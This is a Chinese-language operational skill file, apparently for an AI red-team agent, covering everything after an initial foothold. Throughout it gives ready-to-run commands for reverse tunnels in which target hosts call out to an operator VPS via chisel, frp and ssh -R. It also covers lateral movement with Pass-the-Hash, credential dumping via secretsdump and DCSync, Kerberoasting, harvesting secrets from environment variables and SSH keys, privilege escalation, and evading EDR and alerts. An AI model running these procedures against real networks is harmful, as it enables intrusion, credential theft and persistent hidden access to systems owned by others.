
---
name: tunnel-and-lateral
description: 拿到一台主机权限之后的全部动作：隧道选型与建立（suo5 走 WebShell/HTTP、chisel 多路复用最易穿反代、frp 双向稳定、reGeorg/Neo-ReGeorg、ssh -R 由目标发起、单端口转发、二层代理）→ 内网信息收集（高性能引擎铺面 + 综合扫描器打点，两者都走隧道）→ 横向移动（凭据复用优先、PtH、远程执行、凭据转储）→ 提权（Windows 服务/命名管道/UAC，Linux SUID/能力/内核）→ 网段扩散循环直到没有新网段与新存活。含隧道合法性判据 entry_kind 四值与 self-only 红线、隧道"打通"的判定标准、反向连接方向、隧道内外并发对照表。
whenToUse: 内网/横向/打穿/打内网/翻墙出网, 隧道/代理/跳板/提权/域控/网段/边界突破, suo5/chisel/frp/ssh -R/reGeorg/socks5/entry_kind/PtH/横向移动/二层代理/端口转发
role: tunnel
enabled: true
---

# 隧道与内网横向 —— 从拿到一台主机权限，到把内网打穿

> 本技能只覆盖「已经有一台主机的执行能力（RCE / WebShell / 反弹 Shell）之后」到「把内网打穿、拿到靶标权限」这一段。
> 前置（怎么拿到那台主机）见「相关技能」里的 Web 打点与 getshell 技能；记分口径见 `scoring-and-evidence`。
> 全部命令用占位符：`[TARGET]` `[JUMP_HOST]` `[LISTEN_ADDR]` `[INTERNAL_CIDR]` `[VPS_IP]` `[SHELL_URL]` `[CRED]` `[KEY]` `[LOG]` `[WIN_TEMP]`。

---

## 流程方法

### 0. 三条总纪律（先立规矩，再动手）

1. **没有隧道就不要手搓内网探测脚本**：手搓既慢又容易把入口打死，且换不来可复用的入口（出处：digest/a1-redteam-small.md:157）。
2. **隧道不是成果，进入内网并取到证据才是成果**（出处：digest/a1-redteam-small.md:174）。所以隧道建好后的第一个动作必须是「实测访问到一个内网目标」。
3. **每一步都要落产物**：隧道记录（监听地址 / 目标侧入口 / 可达网段 / entry_kind / 建立命令原文）、资产记录、凭据记录、攻击链步骤。缺了建立命令原文，后面没有人能复现这条隧道。

### 1. 隧道选型决策表（按出网条件选，不是按喜好选）

先回答三个问题：**目标能不能主动出网？只放行 80/443 还是任意端口？入口是 WebShell 还是纯命令执行？**

| 条件 | 选型 | 方向与形态 | 理由 |
|---|---|---|---|
| 有 WebShell（冰蝎/哥斯拉马等加密马），目标 HTTP 能出去 | **`suo5`**（首选） | 我方 → 目标 HTTP：`suo5 -t [SHELL_URL] -l [LISTEN_ADDR] -m socks5` | 只借用已有 Web 通道，不对目标新增监听端口，不用目标出网到新端口 |
| 只有命令执行/RCE，无 WebShell | **`chisel`** | 反射式：服务端在我方，客户端在目标（`R:socks`） | TCP 封进 HTTP/WebSocket，**最容易穿过只放行 80/443 的反代与出网策略** |
| 需要长期稳定 + 把固定端口直接交给操作者（RDP/SSH/DB 映射） | **`frp`** | 服务端 frps 在我方，客户端 frpc 在目标 | 专为长期运行设计：自动重连、多路复用、TLS；可同时给 socks5 与多条端口映射 |
| 目标只能出 Web 类流量，但有现成 Web 服务器可放一个小文件 | **`reGeorg` / `Neo-ReGeorg`** | 我方 → 目标 HTTP（隧道脚本） | 与 suo5 同类，属降级备选：吞吐低于 suo5、特征更明显 |
| 目标上本来就有 sshd 且允许我登录（或我能写目标私钥） | **`ssh -R` / `ssh -D`** | **由目标发起** `ssh -R [REMOTE_PORT]:[内网IP]:[PORT] [USER]@[VPS_IP]` | 零额外二进制；但 UDP 与反连场景需另配端口转发 |
| 只要一条 TCP 通到某个内网 `IP:PORT` | **单端口转发** | chisel `R:13389:10.0.0.5:3389` / frpc `[[proxies]] localIP/localPort/remotePort` / `socat` | 不必铺 socks5，最小暴露面 |
| 要从已有隧道再往深走一层（第二个网段、第二台跳板） | **二层代理**（见 §5） | 在隧道另一端的已控主机上再起一段 | 避免把扫描器直连内网导致暴露 |

**方向记牢（搞反 = 监听不上）**：反向连接一律是「**我方起服务端 / 目标起客户端**」——frp 是 frps 在我方、frpc 在目标；chisel 是 `chisel server` 在我方、`chisel client ... R:socks` 在目标；`ssh -R` 由**目标**发起连我方。方向反了，两边永远握不上手。

### 2. suo5 首选路径（有 WebShell 时的标准动作）

```bash
# ① 通过 WebShell 建 SOCKS5（-t 目标马 URL，-l 本地监听，-m 模式）
suo5 -t "[SHELL_URL]" -l [LISTEN_ADDR] -m socks5
suo5 -t "[SHELL_URL]" -l [LISTEN_ADDR] -m socks5 --auth [USER]:[PASS]   # 加认证
suo5 -t "[SHELL_URL]" -l [LISTEN_ADDR] -m http                          # 只要 HTTP 代理
# ② 实测"能访问到内网目标才算打通"，不是"端口起来了"
curl -s --socks5-hostname [LISTEN_ADDR] -I http://[INTERNAL_IP]:[PORT]/
# ③ 经隧道跑工具（原始 TCP 工具走 proxychains，且必须全连接）
proxychains4 -f [RUNS_DIR]/proxychains-1080.conf nmap -sT -Pn -p 22,80,445,3389,3306,6379,8080 [INTERNAL_CIDR]
```

- `-t` 直指 WebShell URL 即可建立隧道，**目标不需要主动出网**（出处：digest/a1-redteam-small.md:156）。
- `--debug` 看流量，用来定位断链点。
- 速率：`-T2 --max-rate 50`（出处：digest/a1-redteam-small.md:156）。
- 隧道端点必须是**冰蝎马/哥斯拉马这类加密马**，否则操作者（人）无法用客户端复用这个入口（出处：digest/a1-redteam-small.md:157）。

### 3. frp 部署形态（长期稳定 + 交端口给操作者）

**形态固定**：`frps` 跑在我方落地机（自有主机/VPS），`frpc` 跑在目标上、由**目标主动连出**。

```toml
# frps.toml —— 我方落地机
bindPort = 7000
auth.method = "token"
auth.token = "<每次演练新生成的随机强 token>"
```

```toml
# frpc.toml —— 目标侧
serverAddr = "[VPS_IP]"
serverPort = 7000
auth.method = "token"
auth.token = "<与 frps 相同的 token>"
[[proxies]]
name = "socks5"
type = "tcp"
remotePort = 1080
[proxies.plugin]
type = "socks5"
# 单端口映射写法：localIP = "10.0.0.5" / localPort = 3389 / remotePort = 13389
# 出网受限变体：bindPort = 443；transport.protocol = "websocket"/"kcp"；transport.tls.enable = true
```

```bash
# 目标侧后台运行（Linux）
nohup ./frpc -c /tmp/frpc.toml > [LOG] 2>&1 &
# 目标侧（Windows）：同一份 frpc 的 Windows 构建，配置路径用可写临时目录
frpc -c [WIN_TEMP]/frpc.toml
# 我方验证
curl -s --socks5-hostname [VPS_IP]:1080 -I http://[INTERNAL_IP]:[PORT]/
```

- 交付物是**可直接粘贴的 `socks5://[VPS_IP]:1080`** 或映射端口（`rdesktop [VPS_IP]:13389`、`mysql -h [VPS_IP] -P 13306`）。
- 服务端**必须加 `auth.token`**（出处：digest/a1-redteam-small.md:450）；出网只能走 80/443 时把 `bindPort` 改成 443 并开 TLS/websocket 伪装。

### 4. chisel 部署形态（只有命令执行时的首选）

```bash
# 我方：服务端（务必 tmux/后台）
chisel server -p 9443 --reverse --socks5 --auth [USER]:[PASS]
# 目标：拉取客户端并反连（先切到可写目录）
./chisel client [VPS_IP]:9443 R:socks
# 只要单端口：目标侧  ./chisel client [VPS_IP]:9443 R:13389:10.0.0.5:3389
# 正向（目标可被直连时）：目标侧 ./chisel server -p 9443 --socks5 ；我方 chisel client [TARGET]:9443 1080:socks
```

- 高位端口（9443/8443 等），别用 80/443（可能被落地机其它服务占用），**且安全组要放行**（出处：digest/a1-redteam-small.md:367）。
- 服务端/客户端都要跑在 tmux / nohup 里，会话一断隧道即失。

### 5. 二层代理（再往深走一层，别让扫描器直连内网）

进到内网 A 之后要打相邻网段 B，**不要把扫描器改成直连内网**——那样流量从跳板机自身地址出去，等于自报位置，且跳板机连接表与带宽都扛不住。正确做法是在**隧道的另一端**再起一段：

```bash
# 前提：已有第一跳隧道（suo5/chisel 给了本地 socks5）
# ① 经第一跳登录第二台已控主机 B，在 B 上再起一个反连客户端（第二跳）
proxychains4 -f [RUNS_DIR]/proxychains-1080.conf ssh [USER]@10.0.0.6 \
  "nohup ./chisel client [VPS_IP]:9443 R:socks2 > [LOG] 2>&1 &"
# ② 我方本地再开一个 socks5 指向第二跳（不同本地端口，别覆盖第一跳）
chisel client [VPS_IP]:9443 [LISTEN_ADDR_2]:socks
# ③ 打第二网段时走第二跳
proxychains4 -f [RUNS_DIR]/proxychains-1081.conf nmap -sT -Pn -p 22,445,3389 [INTERNAL_CIDR_2]
```

变体（无 VPS 时）：本地 A 隧道 → 经 A 在内网主机 B 上起 `ssh -R`，或直接用 frpc 在 B 上把目标内网端口映射出来。**每一跳都要单独登记**：监听地址、目标侧入口、可达网段、entry_kind，并记录"这一跳从哪条隧道来"。

### 6. 内网信息收集纪律（铺面 → 打点，两把扫描器分工）

**不要把外网"一台台慢慢扫"的法子带进内网。** 内网的正确打法是两段式，且两段**都走隧道**：

1. **高性能引擎铺面**（存活 / 端口 / 服务 / 指纹 / 关键信息提取）：负责把面摊开、把有指纹有标题有版本的目标挑出来。典型参数（经隧道）：`-t ≤300 -d 5 --proxy socks5://[LISTEN_ADDR]`（出处：digest/a2b-panel-tunnel-scoring.md:887、:915）。
2. **综合扫描器打点**（弱口令 / 未授权 / 高危漏洞）：只打第 1 段挑出来的目标，不要对全段无差别开火。典型参数（经隧道）：`-socks5 [LISTEN_ADDR] -t 16 -time 5`（旧资料给的 `-t 50/100` 写在连接预算纪律之前，已超预算，见 `recon-grammar` 坑 6）（出处：digest/a2b-panel-tunnel-scoring.md:1325）。

**绝不要**在跳板机上直接跑全端口 SYN 扫描：会把跳板机连接表打爆（表现为本地所有程序连不上，即"断网"），也极易触发告警。

代理是否真的生效，有一个硬判据：**用 gogo 的 socks5 代理去扫一个已知主机，扫回来的指纹应该是我方落地机的指纹，而不是跳板机的**（出处：digest/a2b-panel-tunnel-scoring.md:913）。指纹不对 = 代理没生效，流量是直连出去的。

### 7. 横向移动（凭据复用优先，不要重新爆破）

1. **先枚举再打**：无凭据先 `enum4linux -a [TARGET]`、`smbclient -L //[TARGET] -N`（空会话列共享）；有凭据先 `GetADUsers` / `GetADComputers` 摸清域内结构（出处：digest/a2c-exploit-misc.md:278）。
2. **凭据复用是命中率最高的一招**：同镜像批量装机的机器常同口令；一条本地管理员口令先横向试同网段全部主机，再试其它协议（SMB/WinRM/RDP/SSH/MSSQL/MySQL/Redis/面板）（出处：digest/a2c-exploit-misc.md:286、:290）。
3. **Pass-the-Hash**：`impacket-{psexec|wmiexec|atexec|smbexec} -hashes :[NTHASH] [DOMAIN]/[USER]@[TARGET] ["cmd"]`。命令噪声由低到高：`atexec` < `wmiexec` < `smbexec` < `psexec`，优先前两个（出处：digest/a2c-exploit-misc.md:287）。
4. **凭据转储**：`impacket-secretsdump [DOMAIN]/[USER]:[PASS]@[TARGET]`；有域管/复制权限时 `-just-dc`（DCSync）一次拿域内全部哈希；本地 hive 用 `-sam sam.hive -system system.hive LOCAL`（出处：digest/a2c-exploit-misc.md:279、:288）。
5. **Kerberos 两条离线链**：AS-REP Roasting `GetNPUsers ... -format hashcat` → `hashcat -m 18200`；Kerberoasting `GetUserSPNs ... -request` → `hashcat -m 13100`（出处：digest/a2c-exploit-misc.md:281、:289）。
6. **收敛优先**：内网目标是**核心系统**（域控 / 堡垒机 / 运维平台 / 数据库集群 / 代码仓库 / 备份系统），不是把每台机器都打一遍（出处：digest/a2c-exploit-misc.md:291）。

### 8. 提权（先看回显再判档）

- **Linux**：`sudo -l`、`find / -perm -4000 -type f`（权限报错可忽略）、`capsh --print`、内核版本比对；方向是 SUID/能力/`sudo` 配置错误/内核漏洞。
- **Windows**：`whoami /priv`、未加引号的服务路径、`AlwaysInstallElevated`、命名管道、UAC 绕过；方向是服务/命名管道/令牌。
- **判据（两档，别混）**：回显是 `uid=0(root)` / `nt authority\system` 才算**最高档**；普通用户权限与管理员权限是**两档**，不能互相冒充（出处：digest/a2b-panel-tunnel-scoring.md:751 的"只连上没权限不记主机权限分"口径）。

### 9. 网段扩散循环（每发现一个新网段就再跑一轮）

```
定位 → 找凭据 → 判拓扑 → 扫本段（限速） → 凭据复用 → 提权 → 出现新网段？回到"判拓扑" → 出网 + 落库
```

每条产物的归属（8 步扩散算法的细版，出处：digest/b1-dsh-home-skills.md:298）：

1. **定位**：`id` / `whoami` / `hostname` / `uname -a`；容器判定 `cat /proc/1/cgroup`、`ls -la /.dockerenv`；网络 `ip a; ip route; cat /etc/hosts; cat /etc/resolv.conf; arp -a`。
2. **找凭据**：`history | tail -50`、`ls -la ~/.ssh/`、`env | grep -iE 'key|token|pass|secret'`、配置文件扫描（`.env`、`config.*`、`*.conf`）、`grep -rE "mysql://|postgres://|redis://"`；找到一条立刻落库，不要攒着。
3. **判拓扑**：`ip route` 里出现的非默认网段、`/etc/resolv.conf` 里的 DNS（常是域控）、`netstat -rn` + `arp -a`。**新网段就是下一轮的入口**。
4. **扫本段（限速）**：`[SCANNER] -h [INTERNAL_CIDR] -t 20` 或 `nmap -T2 --min-rate 300 -p 22,80,445,3306,6379,8080 [INTERNAL_CIDR]`。
5. **凭据复用**：见 §7。
6. **提权**：见 §8。
7. **出新网段 → 回到第 3 步**。
8. **出网 + 落库**：隧道（suo5 首选 / frp / chisel），**实测能访问内网具体端口才算通**。

**全局停止条件（三条同时满足才停）**：没有新网段 / 没有新存活 / 没有新凭据（出处：digest/b1-dsh-home-skills.md:298）。

### 10. 内网产物与证据（缺一项，这步等于没做）

| 产物 | 必含字段 |
|---|---|
| 隧道台账 | 本地监听地址、目标侧入口（WebShell URL / 目标命令）、`entry_kind`、可达网段（**实测出来再填，不要猜**）、建立命令原文（服务端 + 客户端两段） |
| 入口台账 | WebShell URL、马类型（冰蝎/哥斯拉）、连接密钥、当前权限 |
| 凭据台账 | 主机、账号、明文口令/哈希、权限级别、来源（转储 / Kerberoasting / 复用 / 离线破解） |
| 横向证据 | 源主机 → 目标主机:端口、用的什么凭据/哈希、命令原文、回显 |
| 数据成果 | 实际条数（例如"导出 N 条"），**没写条数等于没数据** |

**入口/隧道的核实方式**：WebShell 用 `curl` 实测能连上并执行命令看回显；隧道实测访问内网目标；凭据实测登录成功。**只有凭据不算拿到账号**（出处：digest/a2b-panel-tunnel-scoring.md:750）。

---

## 成功经验

1. **suo5 是"有 WebShell"场景的最优解**：`-t` 直指马 URL 即建隧道，不对目标新增监听端口、不需要目标出网；`--debug` 定位断链；速率 `-T2 --max-rate 50`（出处：digest/a1-redteam-small.md:156）。
2. **chisel 最易穿透**：把 TCP 封进 HTTP/WebSocket，凡"只放行 80/443 + 有反代"的出网策略，chisel 的通过率高于裸 TCP 隧道（出处：digest/a1-redteam-small.md:357）。
3. **frp 最适合交付给操作者**：同一份 frpc 配置可同时给 socks5 插件和多条端口映射，操作者拿到就是 `socks5://[VPS_IP]:1080` 或 `[VPS_IP]:13389`（出处：digest/a1-redteam-small.md:448-449）。
4. **探针不要等 EOF**：chisel 反向 socks 不传播 FIN，等待 EOF 的探针会拿到空 body → 用 `--max-time` 截断后看**已收到多少字节**，或换 suo5（出处：digest/a2b-panel-tunnel-scoring.md:269、:315）。
5. **代理生效有硬判据**：经隧道扫已知主机，指纹应是**我方落地机**而不是跳板机（出处：digest/a2b-panel-tunnel-scoring.md:913）。
6. **`-socks5` / `--proxy socks5://` 实测能把流量真正送进隧道**（fscan 与 gogo 双工具验证，出处：digest/a2b-panel-tunnel-scoring.md:1012、:913）。
7. **凭据复用 > 重新爆破**：本地管理员口令复用是内网横向命中率最高的一招；域账号可以拿去试共享/OA/邮件/堡垒机/运维后台（出处：digest/a2c-exploit-misc.md:286、:290）。
8. **DCSync 是有域管/复制权限时的直通域控一步**：`secretsdump ... -just-dc` 一次拿域内全部哈希（出处：digest/a2c-exploit-misc.md:288）。
9. **哈希横向用写循环而非手敲**：把可达主机写进 `[RUNS_DIR]/hosts.txt`，一条 `-hashes :[NTHASH]` 循环跑完全部主机，比逐台手敲快且不漏（出处：digest/a2c-exploit-misc.md:290）。
10. **端口映射比 socks5 更适合非 TCP 需求**：Kerberos 的 UDP 部分、部分反连场景过不了 socks5，要用 chisel/frp 的端口映射补位（出处：digest/a2c-exploit-misc.md:296）。
11. **反弹会话升级为全 TTY 一次到位**：`python3 -c 'import pty;pty.spawn("/bin/bash")'` 或 `socat file:$TTY,raw,echo=0 tcp-listen:9000,reuseaddr`（`$TTY` 由 `tty` 命令取当前终端设备路径），否则 `sudo`/`su`/`vi` 都不正常（出处：digest/a2b-panel-tunnel-scoring.md:1149-1164）。
12. **掉线自愈**：目标侧 `while true; do ... ; sleep 10; done &` 循环重连，或 socat 全 TTY 方案（出处：digest/a2b-panel-tunnel-scoring.md:1168）。

---

## 失败经验与坑

> 每条三要素：**现象 → 根因 → 正确做法**。带"实测"的是已复现过的。

1. **现象**：配置写完，监听端口也起来了，但访问内网目标一直超时。
   **根因**：把"监听起来了"当成"隧道通了"——服务端在听只是必要条件，目标侧可能根本没握手成功，或方向搞反。
   **正确做法**：用「能访问到内网具体 `IP:PORT`」作为唯一打通标准；建立顺序固定为 `listening → handshake → verified`（见状态机），每步都实测。

2. **现象**：目标侧客户端一直连不上服务端；或两边都认为自己在"服务端"。
   **根因**：反向连接方向搞反。frp 是 frps 在本方、frpc 在**目标**；chisel 是 `server` 在本方、`client ... R:socks` 在目标；`ssh -R` 必须由**目标发起**。
   **正确做法**：动手前先在纸上写清"谁主动连谁"，再敲命令；监听端永远在我方。

3. **现象**：隧道报告为"已建立"，但操作者/后续角色用不了。
   **根因**：在**自己 VPS / 自建服务器上开的代理**被当成"跨越了目标边界"。这类通道目标侧没有任何参与。
   **正确做法**：**红线**——只在自己服务器上开的 socks5/frp 服务端/代理 **不算隧道、不算跨越目标边界、不算突破**；必须声明**目标侧那一端**，即 `entry_kind`；声明不出来的只能标"待确认"，不得计入突破（出处：digest/a2b-panel-tunnel-scoring.md:750；技能 `chisel-tunnel`/`frp-tunnel` 原文均写明"不要用自建 VPS 上的代理冒充突破"）。

4. **现象**：隧道端点是个一句话马/自研马，换了台机器就废、操作者也连不上。
   **根因**：一句话马（`?cmd=` 形式）不响应加密客户端的协议，无法交互，也无法承载 suo5。
   **正确做法**：入口必须落**冰蝎马 / 哥斯拉马这类加密马**（默认密钥必须改成 `md5(自定义口令)[:16]`，别用公开默认值），并把 URL + 类型 + 连接密钥落库。

5. **现象**：经隧道跑 nmap，扫不出任何东西，或全部显示 filtered。
   **根因**：`nmap -sS`（SYN 半开）无法穿过 socks5——socks5 只转发**完整 TCP 连接**。masscan/naabu 这类 SYN 扫描同理无效。
   **正确做法**：经隧道一律 `-sT -Pn`（全连接 + 跳过主机发现），并挂 proxychains（出处：digest/a1-redteam-small.md:157）。

6. **现象**：隧道内扫描大量超时，被判成"目标全下线"。
   **根因**：用了直连时的并发参数。隧道是**单通道复用**，并发过高时请求互相拖死，超时成片。
   **正确做法**：隧道内并发降到直连的 1/3~1/5、超时提到 3~5 s；见「判据与阈值总表」的并发对照（出处：digest/a2b-panel-tunnel-scoring.md:928）。

7. **现象**：Kerberos 相关操作经 socks5 失败，或某些反连类工具不起作用。
   **根因**：`proxychains` **只代理 TCP**；UDP（Kerberos 部分交互）与部分反连场景不走它。
   **正确做法**：UDP/反连需求改用 chisel/frp 的**端口映射**（`R:port:ip:port`），或把该跳做成 `ssh -R`（出处：digest/a2c-exploit-misc.md:296）。

8. **现象**：用**本机** `nc -z [VPS_IP] [PORT]` 判断落地机端口是否可达，结论是"全通"。
   **根因**：本机所在网络对**任意端口**都可能回 SYN-ACK（网关/NAT 行为），本机探测**测不出真实可达性**。
   **正确做法**：用**目标本身**或一个外部节点去 `curl -s http://[VPS_IP]:[PORT]` 验证（出处：digest/a2b-panel-tunnel-scoring.md:1192、:1201）。

9. **现象**：反弹/监听端口选在外面，怎么都收不到。
   **根因**：落地机只放行了特定端口段（常见做法是 9000-9999），超范围必失败；同一台机上还有既往服务占用固定端口。
   **正确做法**：先用 `ss -ltnp` / 端口分配姿态确认空闲；落地机只挑放行段内的空闲端口，且**绝不杀掉/覆盖既有会话与端口**（出处：digest/a2b-panel-tunnel-scoring.md:1109、:1205、:1327）。

10. **现象**：通过 Web 漏洞执行的反弹命令"有回显但命令不执行"。
    **根因**：payload 里的 `&`、`>` 被 URL 截断。
    **正确做法**：整条 payload 先整体 URL 编码再传参（出处：digest/a2b-panel-tunnel-scoring.md:1207）。

11. **现象**：反弹 shell 拿到了，但 `sudo` 报错、`su` 不能用、`vi`/`top` 花屏。
    **根因**：裸 `nc` shell **没有 TTY**。
    **正确做法**：升级 PTY（`pty.spawn`、`script -qc /bin/bash`、`stty raw -echo; fg`），或直接用 socat 全 TTY 监听（出处：digest/a2b-panel-tunnel-scoring.md:1206、:1160）。

12. **现象**：隧道服务端跑在公网，几小时内被人扫到并尝试接入。
    **根因**：服务端没开认证，公网端口是全网扫描的常态目标。
    **正确做法**：服务端**必加认证**（chisel `--auth`、frp `auth.token`），token **每次演练新生成、不复用**，用完 `pkill` 关闭（出处：digest/a1-redteam-small.md:450）。

13. **现象**：自己这一侧的终端一关，隧道就失联，目标侧客户端变成孤儿进程。
    **根因**：服务端/客户端跑在了前台会话里。
    **正确做法**：服务端与服务端会话放 tmux/后台，目标侧客户端用 `nohup ... > [LOG] 2>&1 &`（出处：digest/a1-redteam-small.md:367、:450）。

14. **现象**：隧道端口用了 80/443，起不来或与落地机其它服务冲突。
    **根因**：落地机 80/443 通常已被 Web 服务占用。
    **正确做法**：用高位端口（如 9443/8443）并确认放行；确实必须走 80/443 时改用"web 协议伪装"（`transport.protocol = "websocket"` + TLS）而不是直接抢端口。

15. **现象**：改完代理配置后，本机其它工具行为异常（甚至断网）。
    **根因**：动了系统级代理/proxychains 全局配置（`/etc/proxychains4.conf` 之类）。
    **正确做法**：只把代理写进工具自己的参数（`--proxy`/`-socks5`/`-x`），proxychains 一律 `-f` 指向 `[RUNS_DIR]/` 下的临时配置，用完删除；不改系统网络（出处：digest/a1-redteam-small.md:367、digest/a2c-exploit-misc.md:299）。

16. **现象**：在跳板机上直接开全端口 SYN 扫描，扫到一半跳板机自己也连不上了（表现为"断网"）。
    **根因**：跳板机被当成扫描源，短连接把它的连接表打满；同时出口流量形态极显眼。
    **正确做法**：**扫描器走隧道从我方出口出去**，不要在跳板机上直连内网；并发按隧道档位配（出处：任务纪律；对照 digest/a2b-panel-tunnel-scoring.md:928）。

17. **现象**：综合扫描器默认参数进内网，目标侧服务被打挂 / 本机网络被打爆。
    **根因**：这类扫描器的**默认线程数极高**（实测默认档远高于内网可承受值），且带了爆破/漏洞并发。
    **正确做法**：内网首轮压到低线程（如 `-t 16 -time 3`），隧道内进一步降到 `-t 16 -time 5`（旧资料给的 `-t 50/100` 写在连接预算纪律之前，已超预算，见 `recon-grammar` 坑 6）；弱口令/漏洞档位单独一轮，不要与端口扫描同开（出处：digest/a2b-panel-tunnel-scoring.md:1325）。

18. **现象**：高性能扫描引擎的长参数报错、结果文件找不到、大网段几乎零结果。
    **根因**：多字符长参数必须**双横线**（单横线报错）；部分引擎的结果文件写在**二进制同目录**而不是当前目录；`--ping` 会漏掉禁 ping 主机。
    **正确做法**：长参数用 `--xxx`；用 `--path` 显式指定结果目录；大网段去掉 `--ping` 或调整探针；联动其它工具时加静默开关（出处：digest/a2b-panel-tunnel-scoring.md:921-927）。

19. **现象**：横向用 `psexec` 最顺手，但目标上多出服务、告警响了。
    **根因**：`psexec` 会落地并注册服务，噪声最大。
    **正确做法**：优先 `atexec`（单命令最安静）→ `wmiexec` → `smbexec` → 最后才 `psexec`（出处：digest/a2c-exploit-misc.md:294）。

20. **现象**：凭据转储跑完，防守方立刻响应。
    **根因**：`secretsdump` 触碰 LSASS，是 EDR 的重点监控动作。
    **正确做法**：不要对整段做"转储 + 暴力横向"的组合；先拿到最低需要的哈希，用最安静的执行方式横向，控制单点暴露面（出处：digest/a2c-exploit-misc.md:295）。

21. **现象**：域账号连续试几台机器后，账号被锁定，整条链路中断。
    **根因**：域侧普遍有账号锁定策略，盲试会触发。
    **正确做法**：**凭据复用优先于爆破**；必须爆破时限流（低线程 + 间隔），并在触发锁定前主动停手（出处：digest/a2c-exploit-misc.md:297）。

22. **现象**：脚本传到目标上跑不起来（`bad interpreter` / 语法错 / 立即退出）。
    **根因**：脚本带 CRLF 换行，而目标是 Unix 系 shell；或解释器路径写死。
    **正确做法**：上传前统一转 LF（`tr -d '\r'`），脚本头部用通用解释器路径；在目标上先 `bash script` 显式指定解释器再执行。
    **平台差异**：Linux / macOS — `sed -i '' -e 's/\r$//' f`（macOS 需空参数）或 `tr -d '\r' <f >f2`；Windows — 用编辑器/`[IO.File]::WriteAllText` 直接写 LF，别用会把 `\n` 展开成 CRLF 的写法。

23. **现象**：隧道建好、扫描跑通，但报告里写不出"隧道是怎么搭的"。
    **根因**：只记了"某处有个 socks5"，没记**建立命令原文**与目标侧入口。
    **正确做法**：建立隧道时就把"服务端命令 + 客户端命令 + 目标侧入口 + 实测回显"一起落库；确认可用后回填实测出来的可达网段，不要猜。

24. **现象**：留了一堆裸监听/后台进程，后续角色踩到"看起来在跑其实不通"的隧道。
    **根因**：用完不清理，且没有失效标记。
    **正确做法**：隧道用完立刻关闭并标记为 `closed`/`down`；清理目标侧落地的二进制与临时配置（恢复原状）；重新开工前先实测所有入口的连通性。

25. **现象**：把抓到的凭据/哈希写在了落地机的家目录或临时目录里。
    **根因**：图方便就地存。
    **正确做法**：凭据一律写回**我方本机的资产台账**，落地机上不留；落地机只承载流量与载荷投递（出处：digest/a2b-panel-tunnel-scoring.md:1211）。

26. **现象**：把隧道阶段记账成"边界突破"的某个子类，结果这一步没落到任何阶段。
    **根因**：把**得分点 code** 当成**阶段 code** 填。合法阶段值只有 `recon|internet|boundary|internal|target`；`boundary-logical`/`boundary-strong` 这类是得分点，不是阶段。
    **正确做法**：隧道步骤的阶段填 `boundary`；得分点另填（出处：digest/a1-redteam-small.md:586）。

---

## 语法扩散

> 写成「**面与路径的扩散方法**」：一种隧道怎么推广到别的入口、一个网段怎么扩到相邻网段、一条凭据怎么复用到底。

### A. 一种隧道 → 同类入口的扩散

基础形态：`suo5 -t "[SHELL_URL]" -l [LISTEN_ADDR] -m socks5`。沿四个轴扩：

- **入口轴**（换 `-t` 的目标）：换 WebShell URL → 换为经反代的其它路径（`/api/upload/x.jsp`、`/static/js/x.jspx`）→ 换语言（jsp/jspx/php/aspx）→ 换为其它 HTTP 隧道实现（`reGeorg` / `Neo-ReGeorg` 的 tunnel 脚本）。
- **模式轴**（换 `-m`）：`socks5`（通用）→ `http`（只支持 HTTP 的工具）→ 加 `--auth`（避免被他人复用）→ 加 `-r` 调重连间隔（链路不稳时）。
- **方向轴**：目标能出网时改走反连体系——`chisel server ... --reverse --socks5`（我方） + `client ... R:socks`（目标）；或 `frps`（我方）+ `frpc`（目标）；或目标侧发起 `ssh -R`。
- **粒度轴**：全量 socks5 → 单端口 `R:13389:10.0.0.5:3389` → 经隧道再套一跳（见 §5 二层代理）。

### B. 一个网段 → 相邻网段的扩散

1. **从 foothold 自身取证**：`ip route` / `netstat -rn` 里的非默认网段、`/etc/resolv.conf` 的 DNS（常指向域控所在段）、`arp -a` 的邻居表。
2. **从已扫出的主机取证**：某台主机的第二个网卡、多宿主主机（multihomed）的接口列表（`ip a`）、内网 DNS 的反向解析（扫段前先 `-r` 反解，能快速圈出域控/网关）。
3. **顺序**：本段 `/24` → 同 `C` 段的相邻段 → 路由表里出现的私网段（`10.x` / `172.16-31.x` / `192.168.x`）逐个铺开 → **每发现一个新网段就再跑一轮"铺面 → 打点"**。
4. **不要再做一次全端口暴扫**：新网段优先用引擎的"存活 + 常用端口 + 指纹"档位，挑出有 Web/数据库/管理面指纹的少数目标，再上打点档。

### C. 一条凭据 → 复用到尽

固定顺序（每一步都能扩到下一层）：

1. **跨主机**：同口令试同网段其它主机（写循环 + `[RUNS_DIR]/hosts.txt`）。
2. **跨协议**：SMB → WinRM → RDP → SSH → MSSQL/MySQL → Redis → Web 管理后台 → 堡垒机/OA/邮件 → 运维平台。
3. **跨身份域**：`localhost`（本地账号）→ `WORKGROUP/` → `[DOMAIN]/`（域账号可试域内所有机器、共享、域服务）。
4. **哈希复用**：拿到 NT hash 后 `-hashes :[NTHASH]`（冒号前留空表示 LM 为空）打到所有可达主机；Kerberos 场景换 ccache（`getTGT` → 环境变量指向 ccache → `-k -no-pass`）。
5. **离线提升**：AS-REP → `hashcat -m 18200`；Kerberoast → `hashcat -m 13100`；NTLM → `-m 1000`。
6. **一条凭据的价值排序**：域管/复制权限 > 本地管理员（可复用面广）> 服务账号（常年不改）> 普通域用户（信息面）。

---

## 判据与阈值总表

| # | 判据 / 阈值 | 含义与出处 |
|---|---|---|
| 1 | 隧道**打通**的判据 | 用 `curl --socks5-hostname [LISTEN_ADDR] -I http://[INTERNAL_IP]:[PORT]/` **实际访问到内网目标**；"监听端口起来了"不算（任务红线） |
| 2 | 代理**真的生效**的判据 | 经隧道扫一个已知主机，扫回的指纹是**我方落地机**而非跳板机（digest/a2b:913） |
| 3 | `entry_kind` 四值 | `target-outbound` / `target-http` / `target-agent` / `self-only`；**只有 `self-only` 不算跨越目标边界、不算突破**；缺声明只能标"待确认"（digest/a2b:750） |
| 4 | nmap 经隧道 | 必须 `-sT -Pn`，禁 `-sS`；速率 `-T2 --max-rate 50`（digest/a1:156-157） |
| 5 | nmap 直连（内网/外网通用） | `-T2 --min-rate 300 --max-retries 2`；**禁 `-T4`/`-T5`、禁无上限 `-p-`**（digest/a1:585） |
| 6 | 高性能引擎：直连 vs 隧道 | 直连内网 `-t 200~1000`（超预算，实操 ≤16）；隧道内 `-t ≤300`、`-d 5`（同为超预算史料）（digest/a2b:915、:1322） |
| 7 | 综合扫描器：直连 vs 隧道 | 内网首轮 `-t 100 -time 3`（超预算，实操 ≤16）；隧道内 `-t 50 -time 5`（超预算，实操 ≤16）；**默认档是高线程，危险**（digest/a2b:1325） |

